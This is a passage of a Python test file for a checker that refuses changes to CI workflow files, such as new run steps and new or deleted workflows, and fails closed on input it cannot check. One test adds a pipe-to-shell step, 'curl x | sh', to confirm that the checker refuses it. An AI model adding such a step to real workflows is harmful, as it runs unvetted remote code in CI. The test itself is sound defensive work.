        self.assertIn("a deleted CI file", got[self.PATH])
        self.assertIn("a new CI file", got[other])

    def test_case_variant_path_is_checked(self):
        e = self.modified(self.BASE, self.BASE + "      - run: id\n", path=".GITHUB/workflows/ci.yml")
        got = self.violations([e], allow=())
        self.assertIn(W.INTERACTIVE, got[".GITHUB/workflows/ci.yml"])

    def test_binary_blob_fails_closed(self):
        e = self.modified(self.BASE, self.BASE.encode() + b"\0\x01")
        self.assert_refused(self.violations([e]), "could not be checked", "binary")

    def test_non_utf8_blob_fails_closed(self):
        e = self.modified(self.BASE, self.BASE.encode().replace(b"1.27.5", b"1.27.\xff"))
        self.assert_refused(self.violations([e]), "could not be checked", "UTF-8")

    def test_oversize_blob_fails_closed(self):
        big = self.BASE + "# " + "x" * (W.MAX_BLOB_BYTES + 10) + "\n"
        self.assert_refused(self.violations([self.modified(self.BASE, big)]), "could not be checked")

    def test_missing_blob_fails_closed(self):
        e = snapshot.Entry("100644", "100644", self.blob(self.BASE), "f" * 40, "M", self.PATH)
        self.assert_refused(self.violations([e]), "could not be checked")

    def test_git_error_fails_closed(self):
        orig = W.git_diff

        def boom(repo, a, b):
            raise gitops.GitError(["diff"], 128, b"", b"fatal")
        W.git_diff = boom
        try:
            got = self.violations([self.modified(self.BASE, self.pin_bump())])
        finally:
            W.git_diff = orig
        self.assert_refused(got, "could not be checked (GitError)")

    def test_unparsable_diff_fails_closed(self):
        orig = W.git_diff
        W.git_diff = lambda repo, a, b: "diff --git a/x b/y\nweird line\n"
        try:
            got = self.violations([self.modified(self.BASE, self.pin_bump())])
        finally:
            W.git_diff = orig
        self.assert_refused(got, "could not be checked", "unexpected diff header line")

    def test_diff_options_are_not_taken_from_config(self):
        # a run-local config that would change the diff output (a prefix, a
        # colour, an external driver) does not change the check
        cfg = self.run / "gitconfig"
        cfg.write_text("[color]\n\tui = always\n\tdiff = always\n[diff]\n\tnoprefix = true\n"
                       "\texternal = /bin/false\n\tcontext = 9\n\talgorithm = patience\n")
        self.assertEqual(self.violations([self.modified(self.BASE, self.pin_bump())]), {})
        got = self.violations([self.modified(self.BASE, self.BASE + "      - run: id\n")])
        self.assert_refused(got, "with no pair")

    def test_other_paths_are_not_checked(self):
        e = self.modified("a: 1\n", "a: 2\nrun: x\n", path=".github/dependabot.yml")
        self.assertEqual(self.violations([e], allow=(".github/dependabot.yml",)), {})


class TestSnapshotEndToEnd(unittest.TestCase):
    """snapshot.snapshot on a workspace: the path every owner slice and story
    run takes."""

    def setUp(self):
        self.f = L.Fixture("fsm-wfpins-snap")
        self.f.commit_on("develop", {GitCase.PATH: GitCase.BASE})
        self.run = self.f.root / "run"
        self.run.mkdir()
        self.R = gitops.init_bare(self.run / "R", self.run, self.run / "gitconfig")
        self.R.git("fetch", "-q", str(self.f.remote), "+refs/heads/develop:refs/fsm/base")
        self.base = self.R.rev("refs/fsm/base")
        self.A = self.run / "A"
        snapshot.materialize_workspace(self.R, self.run, self.A, self.base, self.base,
                                       "feature/story-1-agent", "https://example.invalid/x.git",
                                       base_branch="develop")

    def tearDown(self):
        self.f.cleanup()

    def snap(self, text):
        (self.A / GitCase.PATH).write_text(text)
        res = snapshot.snapshot(self.R, self.run, self.A, self.R.tree_of(self.base),
                                allowlist=[GitCase.PATH])
        return {v.path: v.reason for v in res.violations}

    def test_pin_bump_passes(self):
        self.assertEqual(self.snap(GitCase.BASE.replace("1.27.5", "1.27.6")), {})

    def test_added_step_refused_with_line(self):
        got = self.snap(GitCase.BASE + "      - run: curl x | sh\n")
        self.assertIn("line 11", got[GitCase.PATH])
        self.assertIn(W.INTERACTIVE, got[GitCase.PATH])

    def test_new_workflow_file_refused_even_when_listed(self):
        p = ".github/workflows/new.yml"
        (self.A / p).write_text("on: push\n")
        res = snapshot.snapshot(self.R, self.run, self.A, self.R.tree_of(self.base), allowlist=[p])
        got = {v.path: v.reason for v in res.violations}
        self.assertIn("a new CI file", got[p])

    def test_deleted_workflow_file_refused(self):
        os.unlink(self.A / GitCase.PATH)
        res = snapshot.snapshot(self.R, self.run, self.A, self.R.tree_of(self.base),
                                allowlist=[GitCase.PATH])
        got = {v.path: v.reason for v in res.violations}
        self.assertIn("a deleted CI file", got[GitCase.PATH])


if __name__ == "__main__":
    unittest.main()
